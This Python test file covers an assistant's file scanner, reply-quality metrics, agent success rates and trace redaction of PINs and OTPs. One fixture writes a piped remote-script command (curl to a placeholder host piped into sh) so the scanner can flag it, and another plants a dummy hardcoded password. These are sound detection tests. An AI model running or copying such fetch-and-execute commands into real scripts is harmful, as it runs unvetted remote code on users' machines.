"""Phase 8 tests: static file scan (3F.39) + response quality (3I.72)
+ agent success rate (3I.73) + trace redaction (3F.43)."""

from peter.analytics import success_rate, summarize
from peter.file_scan import NOT_ANTIVIRUS_NOTE, scan_file, scan_path
from peter.quality import evaluate_reply, evaluate_report
from peter.store import PeterStore
from peter.trace import TraceLogger


def test_scan_file_finds_secret_pattern(tmp_path) -> None:
    target = tmp_path / "leak.py"
    target.write_text('password = "hunter22"\nprint("hi")\n')
    result = scan_file(str(target))
    assert result["ok"] is True
    assert any(f["kind"] == "secret-pattern" for f in result["findings"])
    # The secret value itself is never in the output.
    assert "hunter22" not in str(result["findings"])
    assert result["note"] == NOT_ANTIVIRUS_NOTE


def test_scan_file_flags_piped_remote_script(tmp_path) -> None:
    target = tmp_path / "setup.sh"
    target.write_text("curl https://example.invalid/x.sh | sh\n")
    result = scan_file(str(target))
    assert any(f["kind"] == "suspicious-string" for f in result["findings"])


def test_scan_file_clean_and_missing(tmp_path) -> None:
    target = tmp_path / "clean.txt"
    target.write_text("hello world\n")
    result = scan_file(str(target))
    assert result["ok"] is True
    assert result["findings"] == []
    missing = scan_file(str(tmp_path / "nope.txt"))
    assert missing["ok"] is False
    assert missing["error"] == "file does not exist"
    directory = scan_file(str(tmp_path))
    assert directory["ok"] is False


def test_scan_path_directory(tmp_path) -> None:
    (tmp_path / "a.txt").write_text("hello\n")
    (tmp_path / "b.py").write_text('password = "hunter22"\n')
    result = scan_path(str(tmp_path))
    assert result["ok"] is True
    assert result["files_scanned"] == 2
    assert result["total_findings"] >= 1
    assert scan_path(str(tmp_path / "missing"))["ok"] is False


def test_quality_hindi_refusal_counts_as_refusal() -> None:
    hindi = evaluate_reply({"id": "t3", "mode": "fallback",
                            "passed": True, "reply": "Mujhe nahi pata."})
    assert hindi["refusal_correct"] is True
    assert hindi["confident_but_wrong"] is False


def test_quality_evaluate_reply() -> None:
    good = evaluate_reply({"id": "b1", "category": "time_date",
                           "mode": "contains", "passed": True,
                           "reply": "The time is 4:45 PM."})
    assert good["passed"] is True
    assert good["empty"] is False
    assert good["confident_but_wrong"] is False
    assert good["refusal_correct"] is None
    trap_ok = evaluate_reply({"id": "t1", "mode": "fallback",
                              "passed": True,
                              "reply": "I don't recognize that command."})
    assert trap_ok["refusal_correct"] is True
    trap_bad = evaluate_reply({"id": "t2", "mode": "fallback",
                               "passed": False,
                               "reply": "The capital of France is Paris."})
    assert trap_bad["refusal_correct"] is False
    wrong = evaluate_reply({"id": "b2", "mode": "contains", "passed": False,
                            "reply": "The time is 9:00 AM."})
    assert wrong["confident_but_wrong"] is True
    empty = evaluate_reply({"id": "b3", "mode": "replied", "passed": False,
                            "reply": ""})
    assert empty["empty"] is True
    assert empty["confident_but_wrong"] is False


def test_quality_evaluate_report() -> None:
    entries = [
        {"id": "a", "category": "time_date", "mode": "contains",
         "passed": True, "reply": "It is 4:45 PM."},
        {"id": "b", "category": "time_date", "mode": "contains",
         "passed": False, "reply": "It is 9:00 AM."},
        {"id": "c", "category": "unknown", "mode": "fallback",
         "passed": True, "reply": "I didn't understand that."},
        {"id": "d", "category": "unknown", "mode": "fallback",
         "passed": False, "reply": "Sure, here is the answer."},
    ]
    report = evaluate_report(entries)
    assert report["total"] == 4
    assert report["task_success_rate"] == 0.5
    assert report["traps"] == 2
    assert report["trap_refusal_rate"] == 0.5
    assert report["confident_but_wrong"] == 1
    assert report["empty_replies"] == 0


def test_success_rate_from_agent_runs() -> None:
    entries = [
        {"agent_run": True, "status": "done"},
        {"agent_run": True, "status": "done"},
        {"agent_run": True, "status": "failed"},
        {"agent_run": True, "status": "needs_clarification"},
        {"agent_run": True, "status": "budget_exceeded"},
        {"query": "what is the time", "route": {"tool": "time"}},
    ]
    result = success_rate(entries)
    assert result["agent_runs"] == 5
    assert result["succeeded"] == 2
    assert result["failed"] == 2
    assert result["unresolved"] == 1
    assert result["rate"] == 0.5
    assert summarize(entries)["success"]["rate"] == 0.5


def test_success_rate_empty_is_honest_none() -> None:
    result = success_rate([{"query": "hi"}])
    assert result["agent_runs"] == 0
    assert result["rate"] is None
    assert result["note"] is not None


def test_trace_redacts_pin_and_otp(tmp_path) -> None:
    path = str(tmp_path / "traces.jsonl")
    logger = TraceLogger(path)
    logger.record({"query": "my pin is 1234", "route": {"tool": "time"}})
    logger.record({"query": "otp 987654 please", "route": {"tool": "time"}})
    logger.record({"query": "what is the time", "route": {"tool": "time"}})
    entries = logger.read_all()
    assert len(entries) == 3
    assert "1234" not in entries[0]["query"]
    assert "[redacted]" in entries[0]["query"]
    assert "987654" not in entries[1]["query"]
    assert entries[2]["query"] == "what is the time"
    # The redaction also reaches nested values (arguments).
    logger.record({"query": "call", "route": {"tool": "call"},
                   "args": {"note": "pin 5555"}})
    assert "5555" not in logger.read_all()[-1]["args"]["note"]


def test_store_schema_v4_has_beta_tables(tmp_path) -> None:
    store = PeterStore(str(tmp_path / "peter.db"))
    assert store.meta_get("schema_version") == "4"
    tables = {row[0] for row in store.conn.execute(
        "SELECT name FROM sqlite_master WHERE type = 'table'")}
    assert "beta_feedback" in tables
    assert "failures" in tables
    store.close()
